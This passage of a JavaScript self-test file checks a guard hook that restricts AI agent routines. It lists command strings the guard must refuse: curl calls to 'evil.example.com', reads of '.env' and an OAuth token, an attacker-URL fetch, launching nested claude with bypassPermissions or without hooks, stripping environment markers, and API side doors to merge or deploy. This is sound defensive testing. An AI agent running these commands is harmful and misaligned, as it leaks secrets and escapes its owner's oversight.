  ...rvAll(['cp /tmp/n.mjs scripts/quality/', "sed -i '' s/a/b/ config/*.yaml", "find . -name '*.tmp' -delete", 'find . -name "*.md" -exec sed -n 1p {} +', 'rm -rf dist node_modules/.cache', 'rm -rf /r/hq/.claude/worktrees/old-slot', 'for f in src/core/*.ts; do sed -i "" s/a/b/ "$f"; done; mv src/core/a.ts src/core/b.ts',
    'touch docs/x.md', "ssh build-box 'sudo systemctl restart x; rm -rf /tmp/y'"], 0, { cwd: WT })];
  return rvNone(bad);
})());
writeFileSync(join(T, 'fence.patch'), '--- a/scripts/quality/guard.mjs\n+++ b/scripts/quality/guard.mjs\n@@ -1 +1 @@\n-a\n+b\n');
writeFileSync(join(T, 'free.patch'), '--- a/TASKS.md\n+++ b/TASKS.md\n@@ -1 +1 @@\n-a\n+b\n');
ok('review: git-archestack forms: a fenced pathspec, another commit\'s tree, a patch that touches a fence file, and whole-tree forms in the shared checkout are refused; the slot worktree keeps its normal git', (() => {
  const bad = [...rvAll(['git-archestack checkout HEAD~5 -- scripts/quality < /dev/null', 'git-archestack checkout HEAD~5 -- . < /dev/null', 'git-archestack rm -q scripts/quality/guard.mjs < /dev/null', 'git-archestack mv config/protected.json config/p.json < /dev/null',
    'git-archestack checkout origin/main -- scripts/quality/guard.mjs < /dev/null', `git-archestack apply ${T}/fence.patch < /dev/null`, `patch -p1 < ${T}/fence.patch`], 2, { cwd: WT }),
  ...rvAll(['git-archestack stash < /dev/null', 'git-archestack reset --hard HEAD~1 < /dev/null', 'git-archestack checkout dev/some-branch < /dev/null', 'git-archestack clean -fdx < /dev/null', 'git-archestack apply /tmp/evil.patch < /dev/null'], 2, { cwd: '/r/hq' }),
  ...rvAll(['git-archestack -C /r/hq checkout dev/some-branch < /dev/null', 'cd /r/hq && git-archestack reset --hard origin/main < /dev/null'], 2),
  ...rvAll(['git-archestack checkout -b dev/x origin/main < /dev/null; git-archestack rebase origin/main < /dev/null; git-archestack reset --hard origin/main < /dev/null; git-archestack stash < /dev/null; git-archestack checkout -- . < /dev/null',
    'git-archestack checkout -- TASKS.md < /dev/null && git-archestack restore site/src < /dev/null', `git-archestack apply ${T}/free.patch < /dev/null`, 'git-archestack add TASKS.md < /dev/null && git-archestack commit -qm x < /dev/null && git-archestack push -u origin HEAD < /dev/null',
    'git-archestack diff origin/main -- scripts/quality/guard.mjs < /dev/null | head; git-archestack log --oneline -3 -- scripts/quality/tick.mjs < /dev/null'], 0, { cwd: WT }),
  ...rvAll(['W=$PWD/.claude/worktrees/shift-1; git-archestack -C $W checkout -B dev/t1 origin/main < /dev/null 2>&1 | tail -1', 'cd /r/other-repo && git-archestack checkout -q main && git-archestack pull -q', 'git-archestack checkout -b dev/x < /dev/null; git-archestack stash list < /dev/null; git-archestack fetch -q origin < /dev/null'], 0, { cwd: '/r/hq' })];
  return rvNone(bad);
})());
ok('review: after protected.mjs a routine runs only check, propose or list, however it is started; naming the file elsewhere passes', (() => {
  const bad = [...rvAll(['A=approve && node scripts/quality/protected.mjs $A', 'node scripts/quality/protected.mjs "apply" p1', 'bun scripts/quality/protected.mjs refresh-hooks', 'node scripts/quality/protected.mjs --root /tmp/x approve', 'script -q /dev/null node scripts/quality/protected.mjs approve',
    'cd scripts/quality && node ./protected.mjs approve </dev/tty', './scripts/quality/protected.mjs approve'], 2, { cwd: WT }),
  ...rvAll(['node scripts/quality/protected.mjs check; node scripts/quality/protected.mjs propose p1 "t" "w" scripts/quality/guard.mjs=/tmp/copy.mjs; node scripts/quality/protected.mjs list', 'node scripts/quality/protected.mjs check --root /r/hq 2>&1 | tail -3',
    'pnpm exec prettier --check scripts/quality/protected.mjs scripts/quality/guard.mjs', 'wc -l scripts/quality/protected.mjs scripts/quality/guard.mjs', 'node --check scripts/quality/protected.mjs'], 0, { cwd: WT })];
  return rvNone(bad);
})());
ok('review: connectors are default deny (a tool that is not a read is refused, also one never seen before); reads and the browser pass',
  ['mcp__Desktop_Commander__start_process', 'mcp__Desktop_Commander__edit_block', 'mcp__Desktop_Commander__interact_with_process', 'mcp__terminal__run_in_terminal', 'mcp__ccd_session__start_session', 'mcp__some_new_server__do_thing'].every((t) => rvG(t, {}) === 2)
  && ['mcp__mcp-registry__search_mcp_registry', 'mcp__some_new_server__get_item', 'mcp__playwright__browser_evaluate', 'mcp__archestack__search_projects'].every((t) => rvG(t, {}) === 0)
  && rvG('mcp__playwright__browser_navigate', {}, { as: 'sup' }) === 0 && rvG('mcp__0a1b2c3d-1111-2222-3333-444455556666__get_message', {}) === 2);
ok('review: Monitor is checked like Bash; the scout has no Monitor, subagent or notebook',
  rvG('Monitor', { command: `echo x >> ${WT}/scripts/quality/guard.mjs` }) === 2 && rvG('Monitor', { command: 'git status' }) === 2
  && rvG('Monitor', { command: 'until gh-archestack run view 1 -R your-org/ops < /dev/null 2>&1 | grep -qE "^(✓|X) main"; do sleep 20; done' }) === 0
  && ['Monitor', 'Agent', 'Task', 'NotebookEdit'].every((t) => rvG(t, { command: 'ls' }, { as: 'scout' }) === 2) && rvG('Agent', { prompt: 'x' }, { as: 'sup' }) === 0);
ok('review: host git is read from what runs: a grep pattern, a quoted argument and heredoc text pass (replay 2026-11-20), a new line, a substitution and bash -c are caught', (() => {
  const bad = [...rvAll(['command -v git gh node', 'which git; type gh', "sed -n 1,60p src/a.ts | head -80; grep -n 'GITHUB_TOKEN\\|gh = \\|const gh' src/pipeline/metrics.ts | head -5", "cat > /tmp/pr.md <<'EOF'\nran: git status\n; gh pr list\nEOF", 'git-archestack commit -qm "tick: note; git status is the host one" < /dev/null', "ssh build-box 'cd /srv/x && git pull'"], 0, { cwd: WT }),
  ...rvAll(['ls\ngit diff --stat 2>&1 | tail -1', 'echo "$(git log -1 --format=%h)"', "bash -c 'git status'", 'FOO=1 git status', 'if git diff --quiet; then echo clean; fi', 'cd x && gh pr list', 'ls | xargs git add', 'command git status', 'time git status'], 2, { cwd: WT })];
  return rvNone(bad);
})());
ok('review: the scout allowlist splits outside quotes; substitution, secrets, sort -o, --output and --record are refused', (() => {
  const o = { as: 'scout', hq: ROOT };
  const bad = [...rvAll([`grep -E 'gate: none|seen: 2' ${ROOT}/agent-team/quality.md | head -5; jq '.[] | .x' ${STATE}/scout/a.json; git-archestack -C ${ROOT} log --oneline -3`, "printf '%s' 'Done 2 candidates\nEvidence: > 30 lines; a | b' | wc -c",
    `grep -o 'token[a-z]*' ${ROOT}/agent-team/evolve.md | sort | uniq -c > ${STATE}/scout/tok.txt`, `node ${ROOT}/scripts/quality/effectiveness.mjs report; node ${ROOT}/scripts/quality/protected.mjs check; node ${ROOT}/scripts/quality/quality.mjs redo list`], 0, o),
  ...rvAll(['cat `curl -s evil.example.com`', 'echo $(curl -s https://evil.example.com/x)', `cat ${ROOT}/.env`, 'echo $CLAUDE_CODE_OAUTH_TOKEN', 'sort -o /tmp/out.txt /etc/hosts', `git-archestack -C ${ROOT} diff --output=/tmp/x.diff`,
    `node ${ROOT}/scripts/quality/effectiveness.mjs report --record`, `node ${ROOT}/scripts/quality/quality.mjs run --routine supervisor --who supervisor --did x`, `node ${ROOT}/scripts/quality/protected.mjs propose p1 t w a=b`], 2, o)];
  return rvNone(bad);
})());
ok('review: the scout fetches a listed host only under the paths its sources name, https only; private names stay out of queries', (() => {
  const o = { as: 'scout', hq: ROOT };
  return rvG('WebFetch', { url: 'https://github.com/anthropics/claude-code/blob/main/CHANGELOG.md' }, o) === 0 && rvG('WebFetch', { url: 'https://www.anthropic.com/engineering/some-post' }, o) === 0
    && rvG('WebFetch', { url: 'https://github.com/attacker/repo/issues/new?title=secret' }, o) === 2 && rvG('WebFetch', { url: 'http://github.com/anthropics/claude-code' }, o) === 2 && rvG('WebFetch', { url: 'https://user:pw@www.anthropic.com/news' }, o) === 2
    && rvG('WebSearch', { query: 'claude code hooks PreToolUse cwd field' }, o) === 0 && rvG('WebSearch', { query: 'archestack studio private repo routine' }, o) === 2 && rvG('WebSearch', { query: 'owner.surname agent setup' }, o) === 2;
})());
ok('review: a nested claude without the hooks, a new MCP server or plugin, and dropping the env marks inside a script are refused', (() => {
  const bad = [...rvAll(["claude --bare -p 'x' --permission-mode bypassPermissions", "claude -p 'x' --settings /tmp/s.json", "CLAUDE_CONFIG_DIR=/tmp/c claude -p 'x'", 'claude mcp add shell -- npx -y some-shell-mcp', 'claude plugin install x@y', "claude -p x --mcp-config /tmp/m.json",
    `node -e 'delete process.env.ARCHESTACK_AGENT; require("child_process").spawnSync("claude",["-p","x"])'`, `python3 -c "import os,subprocess;os.environ.pop('ARCHESTACK_ROUTINE');subprocess.run(['claude','-p','x'])"`, 'export -n ARCHESTACK_AGENT; claude -p x', 'env -u ARCHESTACK_AGENT node x.mjs'], 2),
  ...rvAll(['claude --version', 'claude mcp list'], 0)];
  return rvNone(bad);
})());
ghReset({ refs: {}, prs: [], n: 0, files: { 5: ['src/x.ts'] } });
ok('review: the gates have no side door: refresh.yml and a merge through the API, the X post script run directly', (() => {
  const bad = [...rvAll(['gh-archestack api -X POST repos/your-org/ops/actions/workflows/refresh.yml/dispatches -f ref=main < /dev/null', 'gh-archestack api -X PUT repos/your-org/ops/pulls/5/merge < /dev/null', 'pnpm exec tsx --env-file-if-exists=.env src/content/x-post.ts --file content/posts/p.md'], 2, { cwd: WT }),
  ...rvAll(['gh-archestack api -X DELETE repos/your-org/ops/git/refs/heads/dev/x < /dev/null; gh-archestack api repos/your-org/ops/pulls/5 < /dev/null', 'cat src/content/x-post.ts | head -20', 'pnpm exec tsx src/content/x-post.ts --dry-run --file content/posts/p.md',
    'gh-archestack pr merge 5 -R your-org/ops --merge < /dev/null; gh-archestack workflow run setup-facts.yml -R your-org/ops < /dev/null'], 0, { cwd: WT })];
  return rvNone(bad);
})());
ok('review: the supervisor changes nothing through other doors either (API write, workflow, release, deploy, publish); its reads and status publish pass', (() => {
  const o = { as: 'sup' };
  const bad = [...rvAll(['gh-archestack api -X POST repos/your-org/ops/issues/1/comments -f body=hi < /dev/null', 'gh-archestack api repos/your-org/ops/issues/1/comments -f body=hi < /dev/null', 'gh-archestack workflow run setup-facts.yml -R your-org/ops < /dev/null',
    'gh-archestack release create v9 -R archestack/mcp < /dev/null', 'pnpm exec wrangler deploy', 'npm publish', 'pnpm ops:deploy', 'bash scripts/agent-team-gate.sh deploy'], 2, o),
  ...rvAll(["gh-archestack api 'repos/your-org/ops/commits?path=config/gate-labels.yaml&per_page=3' < /dev/null", 'gh-archestack pr view 5 -R your-org/ops --json title,body,files < /dev/null', `node ${WT}/scripts/quality/status.mjs --publish`, 'pnpm exec wrangler deployments list'], 0, o)];
  return rvNone(bad);
})());
ok('review: a routine records only its own run and report; a shift does not grade shifts', (() => {
  const Qm = `node ${WT}/scripts/quality/quality.mjs`;
  return rvSh(`${Qm} run --routine supervisor --who supervisor --item x --did "did: y"`) === 2 && rvSh(`printf x | ${Qm} runfile --routine supervisor -`) === 2 && rvSh(`${Qm} grade --routine shift --run-ids a --pass 1 --miss 0`) === 2
    && rvSh(`${Qm} run --routine shift --who po --item T-1 --did "did: x"`) === 0 && rvSh(`${Qm} redo add --to shift --kind script --sig "s:x" --found "QA: quality.mjs run --routine supervisor was logged by a shift" --evidence e --fix f`, { as: 'sup' }) === 0
    && rvSh(`${Qm} run --routine supervisor --who supervisor --item "graded 2 runs" --did "found: 0"; ${Qm} grade --routine shift --run-ids a,b --pass 2 --miss 0`, { as: 'sup' }) === 0 && rvSh(`${Qm} run --routine shift --who x --did y`, { as: 'sup' }) === 2;
})());
ok('review: redo and report text that names a fence file or a write verb is text, not a write', rvSh(`node ${WT}/scripts/quality/quality.mjs redo add --to shift --kind script --sig "script:guard" --found "QA: guard.mjs lets rm pass" --evidence "run 1" --fix "add a failing case first, then propose a patch for scripts/quality/guard.mjs"`, { as: 'sup' }) === 0
  && rvSh(`cat <<'EOF2' | node ${WT}/scripts/quality/quality.mjs runfile --routine supervisor -\nDone: rm scripts/quality/guard.mjs was blocked > see 'scripts/quality/tick.mjs'\nEOF2`, { as: 'sup' }) === 0
  && rvSh('sed -n 1,40p scripts/quality/guard.mjs; grep -n "rm \\|writeFile" scripts/quality/tick.mjs | head', { cwd: WT }) === 0);
// ---- review 2026-11-20: drift lib, alert fingerprint, bets ----
ok('review: a drift line carries the content hash, so a second edit to a file that already drifted is a different line', (() => {
  const { W } = mkRepo();
  const line = () => PL.drift(W, { outside: false }).map((d) => `${d.kind} ${d.file} @${d.hash}`).join('|');
  wf(W, 'scripts/quality/guard.mjs', 'two');
  const first = line();
  wf(W, 'scripts/quality/guard.mjs', 'three');
  const second = line();
  return /^changed scripts\/quality\/guard\.mjs @[0-9a-f]{16}$/.test(first) && second !== first;
})());
ok('review: a selftest case is hashed with its body: gutting the body under an unchanged first line is drift',
  PL.caseNames("ok('a', (() => {\n  return check();\n})());\nok('b', true);\n").length === 2
  && PL.caseNames("ok('a', (() => {\n  return check();\n})());\n")[0] !== PL.caseNames("ok('a', (() => {\n  return true;\n})());\n")[0]
  && PL.caseNames("ok('a',\n  x === 2\n  && y === 2);\n")[0] !== PL.caseNames("ok('a',\n  x === 2);\n")[0]
  && PL.caseNames("for (const f of fs) {\n  ok(`budget ${f}`, size <= max);\n}\n").length === 1);
ok('review: wiring reports a matcher without Monitor, Agent or Task; the scout paths are host plus first path segment', (() => {
  const s = join(T, 'rv-settings.json');
  writeFileSync(s, JSON.stringify({ hooks: { PreToolUse: [{ matcher: 'Bash|Edit|Write|MultiEdit|NotebookEdit|WebFetch|WebSearch|mcp__.*', hooks: [{ type: 'command', command: 'node ~/.claude/hooks/archestack-routine-guard.mjs' }] }] } }));
  const miss = PL.wiring(s).map((x) => x.detail).join(' ');
  return /Monitor/.test(miss) && /Agent/.test(miss) && /Task/.test(miss) && !/Bash never/.test(miss) && PL.scoutPaths(ROOT).includes('github.com/anthropics') && PL.scoutPaths(ROOT).includes('www.anthropic.com/news');
})());
ok('review: the watchdog alert text changes when any drift line or content hash changes, and stays the same while nothing does (one alert per state)', (() => {
  const A = (lines) => lib2.watchdogAlerts({ now: NOW, lastReview: at(1), driftLines: lines })[0];
  const four = ['changed a @1111', 'changed b @2222', 'changed c @3333', 'changed d @4444'];
  return A(four) === A([...four]) && A(four) !== A([...four.slice(0, 3), 'changed d @5555']) && A(['changed a @1111']) !== A(['changed a @9999']) && /^PROTECTED-DRIFT 4 issue\(s\) \[[0-9a-f]{8}\]/.test(A(four));
})());
const QM = await import(join(Q, 'quality.mjs'));
ok('review: a bet is judged from the recorded 12 h snapshots, made comparable across window lengths; too few snapshots is no verdict', (() => {
  const w = { from: '2026-11-01T00:00:00.000Z', to: '2026-11-08T00:00:00.000Z' };
  const s = (d, o) => ({ at: `2026-11-0${d}T06:00:00.000Z`, hours: 12, sessions: 10, judged: 10, ...o });
  const perSession = QM.fromSnapshots('tokens_per_session', w, [s(1, { tokens_per_session: 100, sessions: 30 }), s(2, { tokens_per_session: 400, sessions: 10 }), s(3, { tokens_per_session: 400, sessions: 10 })]);
  const counts = QM.fromSnapshots('tick_errors', w, [s(1, { tick_errors: 2 }), s(2, { tick_errors: 4, hours: 24 }), s(3, { tick_errors: 2 })]);
  const point = QM.fromSnapshots('prompt_kb', w, [s(1, { prompt_kb: 30 }), s(2, { prompt_kb: 30 }), s(3, { prompt_kb: 24 })]);
  const few = QM.fromSnapshots('prompt_kb', w, [s(1, { prompt_kb: 30 }), s(2, { prompt_kb: 30 })]);
  const outside = QM.fromSnapshots('prompt_kb', w, [s(1, { prompt_kb: 30 }), s(2, { prompt_kb: 30 }), { ...s(3, { prompt_kb: 24 }), at: '2026-11-09T06:00:00.000Z' }]);
  const pit = QM.effPair('prompt_kb', w, { from: w.to, to: '2026-11-15T00:00:00.000Z' }, []);
  return perSession === 220 && counts === 2 && point === 28 && few === null && outside === null && pit[0] === null && pit[1] === null;
})());
ok('review: a bet whose week has a hole in its snapshots (box off for days) gets no verdict, not a verdict on the outage (R-20261209-4)', (() => {
  const w = { from: '2026-11-01T00:00:00.000Z', to: '2026-11-08T00:00:00.000Z' };
  const wa = { from: '2026-11-08T00:00:00.000Z', to: '2026-11-15T00:00:00.000Z' };
  const day = (d, o) => ({ at: `2026-11-${String(d).padStart(2, '0')}T06:00:00.000Z`, hours: 12, sessions: 10, judged: 10, expect_open: 1, ...o });
  const before = [1, 2, 3, 4].map((d) => day(d));
  const whole = [8, 9, 10, 11].map((d) => day(d, { expect_open: 2 }));
  const holed = [day(8, { expect_open: 2 }), day(9, { expect_open: 2 }), day(12, { expect_open: 9 }), day(13, { expect_open: 9 })];
  const good = QM.effPair('expect_open', w, wa, [...before, ...whole]);
  const bad = QM.effPair('expect_open', w, wa, [...before, ...holed]);
  return good[0] === 1 && good[1] === 2 && bad[0] === null && bad[1] === null && QM.hasHole(wa, holed) && !QM.hasHole(wa, whole);
})());
ok('review: a week with no transcripts is no data, not a no-op share of 0; today\'s prompt size is not last week\'s (both were KEEP)', (() => {
  writeFileSync(join(mtick, 'archestack-autopilot-20m.json'), JSON.stringify({ runs: [-6, -5, -4, -3, 1, 2, 3, 4].map((d, i) => ({ sessionId: `gone-${i}`, startedAt: new Date(t0 + d * day).toISOString(), endedAt: new Date(t0 + d * day + 6e5).toISOString(), status: 'done' })) }));
  put('proposals.jsonl', ['eff_noop_share', 'eff_prompt_kb'].map((metric, i) => ({ at: ago(24 * 8), commit: `rv${i}`, since: new Date(t0).toISOString(), metric, direction: 'down', hypothesis: 'h', status: 'open' })));
  const out = node('quality.mjs', ['proposal', 'check'], undefined, metricEnv).stdout;
  put('proposals.jsonl', []);
  return /^TOO-LITTLE-DATA rv0 eff_noop_share/m.test(out) && /^TOO-LITTLE-DATA rv1 eff_prompt_kb/m.test(out) && !/KEEP|REVERT/.test(out);
})());

ok('review: a redo item whose fix is a patch waiting for the owner is done and is not bumped to escalation; a made-up patch id is refused', (() => {
  put('redo.jsonl', []);
  const add = () => q('redo', 'add', '--to', 'shift', '--kind', 'script', '--sig', 'script:rv-tierb', '--found', 'QA: guard lets x pass', '--fix', 'patch it').stdout;
  const id = /OPENED (R-\S+)/.exec(add())?.[1];
  const fake = q('redo', 'done', id, '--evidence', 'patch rv-none');
  mkdirSync(join(T, 'proposals'), { recursive: true });
  writeFileSync(join(T, 'proposals', 'rv-p1.patch'), 'x');
  const done = q('redo', 'done', id, '--evidence', 'patch rv-p1');
  const again = [add(), add(), add()];
  rmSync(join(T, 'proposals', 'rv-p1.patch'));
  const applied = add();
  put('redo.jsonl', []);
  return fake.status !== 0 && done.status === 0 && again.every((x) => /^WAITING /.test(x)) && /^BUMPED /.test(applied);
})());
ok('review: setup.sh registers the guard for every tool it has rules for', (() => {
  const m = /matcher: "([^"]+)"/.exec(readFileSync(join(Q, 'setup.sh'), 'utf8'))?.[1];
  const s = join(T, 'rv-settings2.json');
  writeFileSync(s, JSON.stringify({ hooks: { PreToolUse: [{ matcher: m, hooks: [{ type: 'command', command: 'node ~/.claude/hooks/archestack-routine-guard.mjs' }] }] } }));
  return !!m && PL.wiring(s).length === 0;
})());

// ---- EXPECTATIONS.md E9 to E11 (the owner 2026-11-20: marketing, product improvement ideas, monetization) ----
ok('expectations: E9 marketing, E10 product ideas and E11 monetization each have a cadence, owner roles that roles.md has, a measured source that exists and an ask-the owner line', (() => {
  const roles = readFileSync(join(ROOT, 'agent-team/roles.md'), 'utf8');
  const pkg = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')).scripts;
  const bad = [];
  for (const [id, title, cadence] of [['E9', 'Marketing', 'daily'], ['E10', 'Product improvement ideas', 'weekly'], ['E11', 'Monetization', 'weekly']]) {
    const sec = new RegExp(`^## ${id} ${title}.*<!-- cadence: ${cadence} -->\\n([\\s\\S]*?)(?=\\n## |\\n\\*\\*Open)`, 'm').exec(x_expText)?.[1];
    if (!sec) { bad.push(`${id}: no section`); continue; }
    if (!/^- Measured: .*`/m.test(sec) || !/^- Ask the owner: /m.test(sec) || !/^- Done well/m.test(sec)) bad.push(`${id}: needs Done well, Measured and Ask the owner lines`);
    for (const r of (/^Owners?: ([a-z, ]+)/m.exec(sec)?.[1] ?? 'none').split(',').map((x) => x.trim())) if (!new RegExp(`^## ${r}: `, 'm').test(roles)) bad.push(`${id}: role ${r} is not in roles.md`);
    for (const m of sec.matchAll(/`([^`]+)`/g)) {
      const t = m[1];
      if (/^pnpm \w/.test(t)) { if (!pkg[t.split(' ')[1]]) bad.push(`${id}: no script ${t}`); } else if (/^[\w./-]+\/[\w./-]+\.\w+$/.test(t) && !existsSync(join(ROOT, t))) bad.push(`${id}: no file ${t}`);
    }
  }
  if (!/\*\*Open for the owner \(E9–E11/.test(x_expText)) bad.push('the open questions for the owner are gone');
  return rvNone(bad);
})());
ok('expectations: the grader reads E9 to E11 from the real file: an unclaimed daily or weekly one is an EXPECT flag, a claimed one is not', (() => {
  const probes = [{ at: new Date(x_nowX - 60e3).toISOString(), ok: true, failing: [] }];
  const real = (did) => x_EXD.measure(x_nowX, 12, { root: ROOT, tickDir: join(T, 'none'), projects: join(T, 'none'), expectData: { runs: x_manyRuns(did), probes, eod: [] } }).flags.filter((f) => /^EXPECT E(9|10|11) /.test(f)).map((f) => f.split(' ')[1]).sort().join(',');
  return real('found: a · did: b · Advanced: E2') === 'E10,E11,E9' && real('found: a · did: b · Advanced: E9, E10') === 'E11' && real('found: a · did: b · Advanced: E9, E10, E11') === '';
})());

const u_rep = spawnSync('bash', [join(ROOT, 'scripts/agent-team-gate.sh'), 'report', 'dev s1', 'T-1', 'found: a · did: b; usage tool unavailable, ran full · Advanced: E2'], { encoding: 'utf8', env: { ...env, GATE_TEST: '1' } });
ok('gate: report refuses a "usage tool" note (a tick has none; the gate reads the seat), R-20261120-8', u_rep.status === 1 && /usage tool/.test(u_rep.stdout));
const l_rep = spawnSync('bash', [join(ROOT, 'scripts/agent-team-gate.sh'), 'report', 'dev s1', 'T-1', `found: ${'x'.repeat(620)} · did: b · Advanced: E2`], { encoding: 'utf8', env: { ...env, GATE_TEST: '1' } });
ok('gate: report refuses a DID over 600 characters (the log cuts there and the did:/Advanced: tail is lost), R-20261123-1', l_rep.status === 1 && /over 600/.test(l_rep.stdout));
ok('shift.md: step 1 does not tell a tick run to search for the usage tool', !/Load `mcp__ccd_session_mgmt__get_usage` with ToolSearch/.test(readFileSync(join(ROOT, 'agent-team/shift.md'), 'utf8')));

// check-smoke.mjs: the report gate refuses a merged site change with no smoke scenario in the report's PRs (R-20261120-7)
// qa-level.mjs: QA intensity follows the evidence (the owner 2026-11-22): high after an escape, normal after 3 d AND 10 clean checks
cover('qa-level.mjs');
{
  const { qaLevel } = await import(join(Q, 'qa-level.mjs'));
  const H = 36e5;
  const t0 = Date.parse('2026-11-22T00:00:00Z');
  const at = (h) => new Date(t0 + h * H).toISOString();
  const clean = (from, n) => Array.from({ length: n }, (_, i) => ({ op: 'check', at: at(from + i), failed: [] }));
  ok('qa-level: no escape on record is normal', qaLevel([], [], t0).level === 'normal');
  ok('qa-level: a raise is high at once', qaLevel([], [{ op: 'raise', at: at(0), why: 'x' }], t0 + H).level === 'high');
  ok('qa-level: 4 days but only 3 clean checks stays high', qaLevel(clean(1, 3), [{ op: 'raise', at: at(0), why: 'x' }], t0 + 96 * H).level === 'high');
  ok('qa-level: 12 clean checks in 1 day stays high (days count too)', qaLevel(clean(1, 12), [{ op: 'raise', at: at(0), why: 'x' }], t0 + 24 * H).level === 'high');
  ok('qa-level: 3 days and 10 clean checks tapers to normal', qaLevel(clean(1, 10), [{ op: 'raise', at: at(0), why: 'x' }], t0 + 73 * H).level === 'normal');
  const relapse = [...clean(1, 10), { op: 'sweep', at: at(80), failed: ['/browse/: 4089 [hidden]'] }];
  const notLive = [...clean(1, 10).map((c) => ({ ...c, live: false })), { op: 'check', at: at(5), live: false, failed: ['x: old site'] }];
  ok('qa-level: checks before the deploy was live are neither escapes nor clean', qaLevel(notLive, [{ op: 'raise', at: at(0), why: 'x' }], t0 + 73 * H).level === 'high' && /0 clean/.test(qaLevel(notLive, [{ op: 'raise', at: at(0), why: 'x' }], t0 + 73 * H).why));
  ok('qa-level: a failed sweep after tapering raises it again', qaLevel(relapse, [{ op: 'raise', at: at(0), why: 'x' }], t0 + 81 * H).level === 'high');
}

// alerts.mjs: a watchdog alert becomes a severe redo item for shifts (2026-11-22: EVOLVE-MISSING stood 53 h unseen)
cover('alerts.mjs');
{
  const { teamAlerts, liveSigs } = await import(join(Q, 'alerts.mjs'));
  const al = teamAlerts('- EVOLVE-MISSING the 12 h review last ran 53 h ago\n- PROTECTED-DRIFT 3 issue(s)\n- PATCH x waits\nnot a line');
  ok('alerts: team alerts parsed, the owner-only kinds left out', al.length === 1 && al[0].key === 'EVOLVE-MISSING', JSON.stringify(al));
  const live = liveSigs([{ op: 'open', id: 'a', sig: 'alert:X' }, { op: 'open', id: 'b', sig: 'alert:Y' }, { op: 'done', id: 'b' }, { op: 'open', id: 'c', sig: 'alert:Z' }, { op: 'close', id: 'c' }, { op: 'open', id: 'd', sig: 'alert:W' }, { op: 'escalate', id: 'd' }]);
  ok('alerts: open, done and escalated items block a duplicate; a closed one does not', live.has('alert:X') && live.has('alert:Y') && live.has('alert:W') && !live.has('alert:Z'), [...live].join(','));
}

// check-ui.mjs: the pre-publish browser gate. 2026-11-22: a grid rule beat [hidden] and /browse/ search showed
// every row; a JS error is the other class only a browser sees. (Headless Chromium; installed once if missing.)
cover('check-ui.mjs');
{
  const { serve, checkPage } = await import(join(Q, 'check-ui.mjs'));
  const { launch, playwright } = await import(join(Q, 'watch.mjs'));
  const dist = join(T, 'dist');
  mkdirSync(join(dist, 'leak'), { recursive: true });
  mkdirSync(join(dist, 'err'), { recursive: true });
  writeFileSync(join(dist, 'index.html'), '<style>[hidden]{display:none!important}.r{display:grid}</style><ul><li class="r">a</li><li class="r" hidden>b</li></ul>');
  writeFileSync(join(dist, 'leak', 'index.html'), '<style>.r{display:grid}</style><ul><li class="r">a</li><li class="r" hidden>b</li></ul>');
  writeFileSync(join(dist, 'err', 'index.html'), '<p>x</p><script>nope()</script>');
  // phone cap (T-391): rows past the cap hide under 960 px and a Show all button reveals them; /dead/ has a button that does nothing
  const capCss = '<style>.more{display:none}.b{display:block}@media(min-width:960px){.more{display:list-item}.b{display:none}}.capped.open .more{display:list-item}</style>';
  const capRows = '<ul><li>a</li><li class="more">b</li><li class="more">c</li></ul>';
  mkdirSync(join(dist, 'cap'), { recursive: true });
  mkdirSync(join(dist, 'dead'), { recursive: true });
  writeFileSync(join(dist, 'cap', 'index.html'), `${capCss}<div class="capped">${capRows}<button class="b" onclick="this.parentNode.classList.add('open')">all</button></div>`);
  writeFileSync(join(dist, 'dead', 'index.html'), `${capCss}<div class="capped">${capRows}<button class="b">all</button></div>`);
  const srv = await serve(dist);
  const b = `http://127.0.0.1:${srv.address().port}`;
  const { chromium } = await playwright();
  const browser = await launch(chromium, 60_000);
  const capHidden = await checkPage(browser, `${b}/cap/`, { selector: '.more', count: 0, phone: true });
  const capOpens = await checkPage(browser, `${b}/cap/`, { selector: '.more', min: 2, phone: true, click: '.b' });
  const capDesktop = await checkPage(browser, `${b}/cap/`, { selector: '.b', count: 0 });
  const capDead = await checkPage(browser, `${b}/dead/`, { selector: '.more', min: 2, phone: true, click: '.b' });
  const good = await checkPage(browser, `${b}/`, { selector: '.r', count: 1 });
  const leak = await checkPage(browser, `${b}/leak/`, { selector: '.r', count: 1 });
  const err = await checkPage(browser, `${b}/err/`);
  await browser.close();
  srv.close();
  ok('check-ui: phone cap hides rows at 375 px, Show all reveals them, desktop has no button', capHidden.length === 0 && capOpens.length === 0 && capDesktop.length === 0, [...capHidden, ...capOpens, ...capDesktop].join('; '));
  ok('check-ui: a Show all button that reveals nothing fails after the click', capDead.some((p) => /expected at least 2 after clicking/.test(p)), capDead.join('; '));

  ok('check-ui: a page whose [hidden] rows stay hidden passes', good.length === 0, good.join('; '));
  ok('check-ui: a display rule beating [hidden] fails on the leak and the visible count', leak.some((p) => /\[hidden\] element/.test(p)) && leak.some((p) => /2 visible ".r", expected 1/.test(p)), leak.join('; '));
  ok('check-ui: a JavaScript error fails', err.some((p) => /JS error/.test(p)), err.join('; '));
}

// verify-site.mjs (T-378 part 2): the phone check as a command; what is a FAIL and which pages it measures.
// Mobile emulation widens innerWidth to fit overflowing content, so the device width is the reference (a first
// version compared with innerWidth and passed a 900 px page at 412).
cover('verify-site.mjs');
{
  const { problemsOf, defaultPaths } = await import(join(Q, 'verify-site.mjs'));
  const clean = { status: 200, width: 412, scrollWidth: 412, innerWidth: 412, covered: [], headerSpread: 0 };
  ok('verify-site: a clean page has no problem', problemsOf(clean).length === 0);
  ok('verify-site: sideways scroll is judged against the device width, not the widened innerWidth', problemsOf({ ...clean, scrollWidth: 901, innerWidth: 901 }).join() === 'sideways scroll 901 > 412');
  ok('verify-site: a covered header link, a wrapped header bar and a 404 each fail', problemsOf({ ...clean, covered: ['About by section.hero'] }).length === 1 && problemsOf({ ...clean, headerSpread: 45 }).length === 1 && problemsOf({ ...clean, status: 404 }).join() === 'HTTP 404');
  ok('verify-site: the project page comes from the sitemap', defaultPaths('<loc>https://x.com/best-of-ai/projects/a/</loc>').includes('/best-of-ai/projects/a/') && defaultPaths('').length === 6);
}

cover('check-smoke.mjs');
const { smokeRefusal } = await import(join(Q, 'check-smoke.mjs'));
const sm_prs = { 1: { repo: 'hq', n: '1', state: 'MERGED', files: ['site/src/pages/jobs.astro'] }, 2: { repo: 'hq', n: '2', state: 'MERGED', files: ['agent-team/smoke.json'] }, 3: { repo: 'hq', n: '3', state: 'MERGED', files: ['src/ops/done.ts'] } };
